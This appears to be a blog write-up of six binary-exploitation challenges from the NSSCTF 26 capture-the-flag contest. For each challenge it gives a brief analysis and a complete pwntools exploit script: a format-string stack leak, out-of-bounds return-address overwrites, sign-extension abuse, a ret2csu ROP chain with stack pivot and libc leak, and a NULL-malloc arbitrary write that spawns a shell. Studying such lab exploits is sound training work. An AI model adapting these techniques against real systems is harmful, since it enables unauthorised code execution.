---
title: NSSCtf26 PWN Writeup
description: NSSCTF 26 PWN 六题解题合集：涵盖格式化字符串、fgets 缓冲逻辑漏洞、数组越界、cdqe 符号扩展、ret2csu 栈迁移 ORW 与 malloc 失败任意写。
pubDate: '2026-10-27'
category: Write-ups
tags:
- CTF
- PWN
- Writeup
- NSS
cover: terminal
---

## nc签到
### 思路
格式化字符串，直接用占位符爆破拼flag即可
### exp
```python
from pwn import *
import re
import struct

context(os='linux', arch='amd64', log_level='info')

ip = 'node.nssctf.cn'  # 靶机地址已脱敏
port = 10000

def probe(n=30):
    """你原来那个递增思路，只是换成一次把栈摊开：0x61616161 落在第几个，
    输入就在第几个参数。注意别超过 127 字节，服务端 fgets(buf,0x80) 会截断。"""
    p = remote(ip, port)
    p.sendlineafter(b'input: ', b'aaaa' + b'.%p' * n)
    data = p.recv(timeout=2)
    p.close()
    return data.decode(errors='replace')


def solve():
    """flag 明文就在参数区第 10 个起，六个 qword 按小端拼回来。"""
    p = remote(ip, port)
    p.sendlineafter(b'input: ', '|'.join('%%%d$p' % i for i in range(10, 16)).encode())
    line = p.recvline().strip()
    p.close()
    try:
        raw = b''.join(struct.pack('<Q', int(x, 16)) for x in line.split(b'|'))
    except ValueError:
        raise SystemExit(f'没读到一组完整指针，回显: {line!r}')
    m = re.search(rb'NSSCTF\{[^}]+\}', raw)
    if not m:
        raise SystemExit(f'参数区里没有 flag，拼回的是: {raw!r}')
    return m.group().decode()


if __name__ == '__main__':
    log.info('栈: ' + probe())
    print(solve())

```
## creeper
### 思路
逻辑漏洞题目，很有意思

<img src="../../images/posts/nssctf26-creeper-1.png" alt="creeper 反编译逻辑示意图" width="390" height="381" loading="lazy" decoding="async">

`fgets` 遇到 `\n` 会停止读取并保留换行符，但当一次性发送多行（如 `1\n1\n1\n`）时，未被本次 `fgets` 读走的数据会留在缓冲区中供后续 `fgets` 继续读取。

<img src="../../images/posts/nssctf26-creeper-2.png" alt="creeper 循环与计数逻辑" width="304" height="136" loading="lazy" decoding="async">

同时DAT_0010410自加有sleep给了我们时间。
### exp
```python
from pwn import *
context(arch='amd64',os='linux')
context.log_level='debug'
p=remote('node.nssctf.cn', 10000)  # 靶机地址已脱敏
sleep(0.2)
p.send(b'1\n1\n1\n')
sleep(0.2)
p.send(b'2\n2\n')
sleep(0.2)
p.send(b'4\n')
sleep(0.1)
p.interactive()
```
## going_run
### 思路

<img src="../../images/posts/nssctf26-going-run.png" alt="going_run 数组越界循环反编译" width="194" height="197" loading="lazy" decoding="async">

循环会导致数组外读写可以覆盖`j`和`i`在栈上的值控制循环覆盖main()的返回地址来在main()退出的时候进入后门
### exp
```python
from pwn import *

context(arch='amd64', os='linux', log_level='info')

elf = ELF('./attachment')
GITF = elf.sym['gitf']                 # 0x40121d: puts("我会记住你的") + system("/bin/sh")
LAST = 0x27                            # 最后一轮 read 的 i，窗口覆盖 0x27..0x2e

chunks = [bytearray(8) for _ in range(0x28)]
chunks[0x18][0] = 0x11                 # j(s+0x18)=0x11，之后自然 +1，到 i=0x27 时变 0x21 走正常返回分支
for i in range(0x15, 0x1d):            # i(s+0x1c)：写 i 本身，read 之后 i++ 才变成 i+1
    chunks[i][0x1c - i] = i
# gitf+8：跳过 endbr64 / push rbp / mov rbp,rsp。main 的 leave;ret 之后 rsp%16==0，
# 直接进 gitf 会让 system() 拿到错位 8 的栈，glibc do_system 里的 movaps 直接崩 SIGSEGV
chunks[LAST] = b'\x00' + p64(GITF + 8)[:7]

payload = b''.join(chunks)
assert len(payload) == 0x28 * 8

p = remote('node.nssctf.cn', 10000)  # 靶机地址已脱敏
p.recvuntil('你跑不过我，你信不信\n'.encode())
p.send(payload)                        # 必须一次写完 320 字节，每轮 read 才拿满 8 字节
p.sendline(b'cat flag; exit')
print(p.recvall(timeout=5).decode('utf-8', 'replace'))
```
## never_arrive
### 思路
既要大于`0x100`又要小于`0x100`:

<img src="../../images/posts/nssctf26-never-arrive-1.png" alt="never_arrive 条件判断反编译" width="488" height="110" loading="lazy" decoding="async">

`vuln`内使用64位寄存器进行比较。

<img src="../../images/posts/nssctf26-never-arrive-2.png" alt="never_arrive 符号扩展汇编" width="515" height="176" loading="lazy" decoding="async">

但是在`main()`里，有明显的`cdqe`来把32位有符号数符号扩展到64位；因为输入只写入`eax`（x86-64 下写 32 位寄存器会清零 `rax` 高 32 位），当 `eax` 为负数（最高位为 1）时，`cdqe` 会将其符号扩展为 `0xffffffff...` 从而影响高 32 位。
### exp
```python
from pwn import *
p=remote('node.nssctf.cn', 10000)  # 靶机地址已脱敏

p.sendafter("\n",b'4294967297')
p.interactive()
```
## random_test
### 思路
见exp

<img src="../../images/posts/nssctf26-random-test-1.png" alt="random_test 反编译结构" width="284" height="131" loading="lazy" decoding="async">

<img src="../../images/posts/nssctf26-random-test-2.png" alt="random_test 关键校验逻辑" width="323" height="180" loading="lazy" decoding="async">

### exp
```python
#!/usr/bin/env python3
# NSSCtf26 / random_test
# 靶机地址已脱敏
#
# ── 三道关 ──────────────────────────────────────────────────────────
# test1  伪随机。种子 n1=114514 写死在 .data，srand 后空转 3 个 rand()，
#        第 4 个 % n2(1825) = 800。glibc 的 rand 是 TYPE_3 加法反馈生成器，
#        序列自 2.0 起固定，所以本机 libc 算出来跟题目 libc(2.31) 一致。
# test2  真随机。getrandom 拿 8 字节二进制，直接 strcmp(输入, rnd)。
#        只有 rnd[0]==0 时 rnd 等于空串，此时发一个空行（read 把 '\n'
#        改成 '\0'）就能过，概率 1/256。失败直接 exit(1)，只能重连。
# vuln   read(0, rbp-0x60, 0x200)，无 canary，返回地址偏移 0x68。
#
# ── 利用思路 ────────────────────────────────────────────────────────
# 程序没有任何输出泄漏点（vuln 只 puts("Ok.")），Full RELRO 改不了 GOT，
# 所以：
#   1. 第一次溢出 ROP 打 puts@plt 泄 read@GOT -> libc base，再原地回 vuln
#   2. 没有 pop rsi / pop rdx，用 __libc_csu_init 的 gadget 搭参数
#   3. 远程 system("/bin/sh") 和 posix_spawn one_gadget 都不通（execve
#      被环境挡掉），改 ORW：open("/flag") -> read -> write
#   4. 一条 ROP 放不下 4 次 csu 调用，先用 csu 调 read 把第二段链写到 bss，
#      再用 leave;ret 把栈搬到 bss 继续执行
from pwn import *
from ctypes import CDLL

context(os='linux', arch='amd64', log_level='info')

LOCAL = False                          # True = 打本地沙箱
HOST, PORT = 'node.nssctf.cn', 10000   # 靶机地址已脱敏
FLAG_PATH = b'/flag\x00'               # 打不出来就换 b'/flag.txt\x00' 或 b'flag\x00'

elf = ELF('./pwn')
# 本地跑的是系统 libc，远程才是题目给的 2.31，偏移完全不同，必须分开
libc = ELF('/usr/lib/libc.so.6' if LOCAL else './libc.so.6')

# ── test1 参数 ──
SEED = 114514          # n1 @ 0x404010
MOD = 1825             # n2 @ 0x404014
FALLBACK_ANS = 800     # 脱机算出来的已知答案，CDLL 挂了就用它

# ── 栈溢出 / gadget ──
OFFSET = 0x60 + 8      # read 目标 rbp-0x60，返回地址在 rbp+8
RET = 0x40101a         # 单纯一个 ret，用来对齐栈（system 之类要求 rsp%16==8）
POP_RDI = 0x401533     # pop rdi; ret（藏在 pop r15 的第二个字节里）
CSU_POP = 0x40152a     # pop rbx; pop rbp; pop r12; pop r13; pop r14; pop r15; ret
CSU_CALL = 0x401510    # mov rdx,r14; mov rsi,r13; mov edi,r12d; call [r15+rbx*8]
LEAVE_RET = 0x401393   # leave; ret，用来把栈搬到 bss

# 0x404020 是 stdout 指针，踩了就没输出；.bss 后面那页空白从这里开始
BSS = 0x404800

MAX_TRIES = 800        # 1/256，800 次不中的概率 ~4%


def test1_answer():
    """srand(n1) -> 空转 3 次 rand() -> 第 4 个 % n2。"""
    try:
        c = CDLL('./libc.so.6')
        c.srand(SEED)
        for _ in range(3):
            c.rand()
        return c.rand() % MOD
    except OSError:
        return FALLBACK_ANS


def start():
    if LOCAL:
        return process(['ctfrun', './pwn'])
    return remote(HOST, PORT, timeout=5)


def pass_test1(p, ans):
    p.recvuntil(b'first number:', timeout=5)
    p.sendline(str(ans).encode())      # int 不能直接 send，要转 bytes


def pass_test2(p):
    """发空行：read 返回 n=1，buf[0] 被改写成 '\\0'，buf 成为空串。
    只有 getrandom 出来的 rnd[0]==0 时 strcmp("", rnd) 才等于 0。"""
    p.recvuntil(b'second number:', timeout=5)
    p.send(b'\n')
    data = p.recvuntil(b'chance to hack.', timeout=3)
    return b'did it' in data


def csu(func_ptr, edi, rsi, rdx, rbp_after=1):
    """拼一次 __libc_csu_init 调用。

    func_ptr: 内存地址，那里存着要调的函数指针（GOT 项或我们自己写到 bss 的）
    edi/rsi/rdx: 三个参数；edi 只有 32 位（mov edi,r12d），所以只能传低地址，
                 这个程序 No PIE，bss 在 0x40xxxx 正好够用
    rbp_after: csu 返回后那个 pop rbp 给它什么值（要 pivot 就填 BSS）

    布局：pop6 -> call -> (rbx+1 == rbp 跳出循环) -> add rsp,8 -> pop6 -> ret
    """
    return [
        CSU_POP, 0, 1, edi, rsi, rdx, func_ptr,   # rbx=0, rbp=1, r12..r15
        CSU_CALL,
        0xdeadbeefdeadbeef,                        # 被 add rsp,8 吃掉
        0, rbp_after, 0, 0, 0, 0,                  # pop rbx, rbp, r12..r15
    ]


def exploit():
    ans = test1_answer()
    log.info(f'test1 答案 = {ans}')

    for i in range(1, MAX_TRIES + 1):
        p = None
        try:
            p = start()
            pass_test1(p, ans)
            if not pass_test2(p):
                p.close()
                continue

            log.success(f'test2 在第 {i} 次连接过关')
            p.recvuntil(b'Input something:', timeout=5)

            # ── stage1：泄 read 的真实地址，然后原地回到 vuln 再读一次 ──
            # 不泄 puts：本机 libc 里 puts 偏移末字节恰好是 0x00，puts(GOT 项)
            # 会把那个 0 当字符串结束符，打印空串。read 的偏移末字节非 0。
            stage1 = flat({OFFSET: [RET, POP_RDI, elf.got['read'], elf.plt['puts'],
                                    elf.sym['vuln']]})
            p.send(stage1)
            p.recvuntil(b'Ok.\n', timeout=3)        # "Ok." 后面这个换行先吃掉
            leak_line = p.recvline(timeout=3).strip()
            if len(leak_line) != 6:                # 地址里带 0x0a 会被截断，换连接
                log.warning(f'泄漏行长度异常 {len(leak_line)}，重连')
                p.close()
                continue
            read_addr = u64(leak_line.ljust(8, b'\0'))
            libc_base = read_addr - libc.sym['read']
            log.success(f'read = {hex(read_addr)}  libc_base = {hex(libc_base)}')

            # ── stage2：csu 调 read(0, bss, 0x400) 把第二段链写进 bss，
            #            再用 leave;ret 把 rsp 搬到 bss 继续执行 ──
            # rbp_after=BSS 让 csu 返回后的 pop rbp 变成 bss 地址，
            # 紧接着的 leave;ret 就是 mov rsp,rbp + pop rbp + ret。
            p.recvuntil(b'Input something:', timeout=5)
            p.send(flat({OFFSET: csu(elf.got['read'], 0, BSS, 0x400, rbp_after=BSS)
                                + [LEAVE_RET]}, length=0x200))
            p.recvuntil(b'Ok.\n', timeout=3)

            # ── stage3：落在 bss 上的 ORW 链 ──
            # [bss+0]    被 leave 的 pop rbp 吃掉，随便填
            # [bss+8]    open(bss+0x300, 0, 0)   路径在 bss+0x300，函数指针在 bss+0x310
            # [bss+0x80] read(3, bss+0x320, 0x100)
            # [bss+0xf8] write(1, bss+0x320, 0x100)
            # 每块 15 个 qword = 0x78 字节，所以偏移是 0x08 / 0x80 / 0xf8
            open_addr = libc_base + libc.sym['open']
            write_addr = libc_base + libc.sym['write']
            seg = flat({
                0x00: 0,
                0x08: csu(BSS + 0x310, BSS + 0x300, 0, 0),
                0x80: csu(elf.got['read'], 3, BSS + 0x320, 0x100),
                0xf8: csu(BSS + 0x318, 1, BSS + 0x320, 0x100),
                0x300: FLAG_PATH,
                0x310: open_addr,
                0x318: write_addr,
            }, length=0x400)
            p.send(seg)

            out = p.recvall(timeout=5)
            text = out.decode(errors='replace').strip('\x00').strip()
            log.success('拿到 flag：' + text.splitlines()[0] if text else '输出为空')
            if text:
                print(text.splitlines()[0])
            p.close()
            return

        except (EOFError, PwnlibException):
            if p:
                try:
                    p.close()
                except Exception:
                    pass
            continue

    log.failure(f'{MAX_TRIES} 次都没打通')


if __name__ == '__main__':
    exploit()
```
## hungry_cat
### 思路
`ghidra`中的字符串数据如果没有被正确识别可以手动修改类型为`string-UTF-8`
直接通过栈内地址偏移修改返回地址即可。
### exp
```python
#!/usr/bin/env python3
# NSSCtf26 / hungry_cat
#
# vuln:
#     read(0, &size, 8);        # 2026-10-26 官方更新版：8 字节（旧版是 2 字节）
#     printf("gift: %p", &off); # 泄漏 &off = vuln_rbp - 0x18
#     p = malloc(size);         # size 超大 -> 返回 NULL
#     read(0, &off, 8);
#     read(0, p + off, 8);      # p == NULL 时就是任意地址写 8 字节
#
# 打点：size 撑爆让 malloc 返回 NULL，再把 vuln 的返回地址改成
#       dininghall + 0x17（0x4011ed）= lea rdi, "/bin/sh"; call system
from pwn import *
context(arch='amd64', os='linux')
context.log_level = 'info'

BIN = './hungry_cat'
HOST, PORT = 'node.nssctf.cn', 10000  # 靶机地址已脱敏

elf = ELF(BIN, checksec=False)


def start():
    if args.REMOTE:
        return remote(HOST, PORT)
    return process(BIN)


p = start()

# size：新版整 8 字节可写，给一个远超可分配上限的值，malloc 必失败返回 NULL。
p.send(p64(0x7fffffffffff))

p.recvuntil(b'gift: ')
leak = int(p.recvline().strip(), 16)      # &off
ret_slot = leak + 0x20                    # vuln 的返回地址
log.info('leak = %#x, ret_slot = %#x' % (leak, ret_slot))

p.send(p64(ret_slot))                     # off = 目标绝对地址（ptr == NULL）
p.recvuntil(b'\xe8\xb5\xb0\xe5\x91\xa2')  # 等“走呢”，确认 off 已被 read 走，避免短读错位
p.send(p64(0x4011ed))                     # dininghall+0x17: lea rdi,"/bin/sh"; call system

if args.CMD:                              # 非交互用：python3 exp.py REMOTE CMD='cat /flag'
    p.sendline(args.CMD.encode())
    p.sendline(b'exit')
    print(p.recvall(timeout=6).decode('utf-8', 'replace'))
else:
    p.interactive()
```
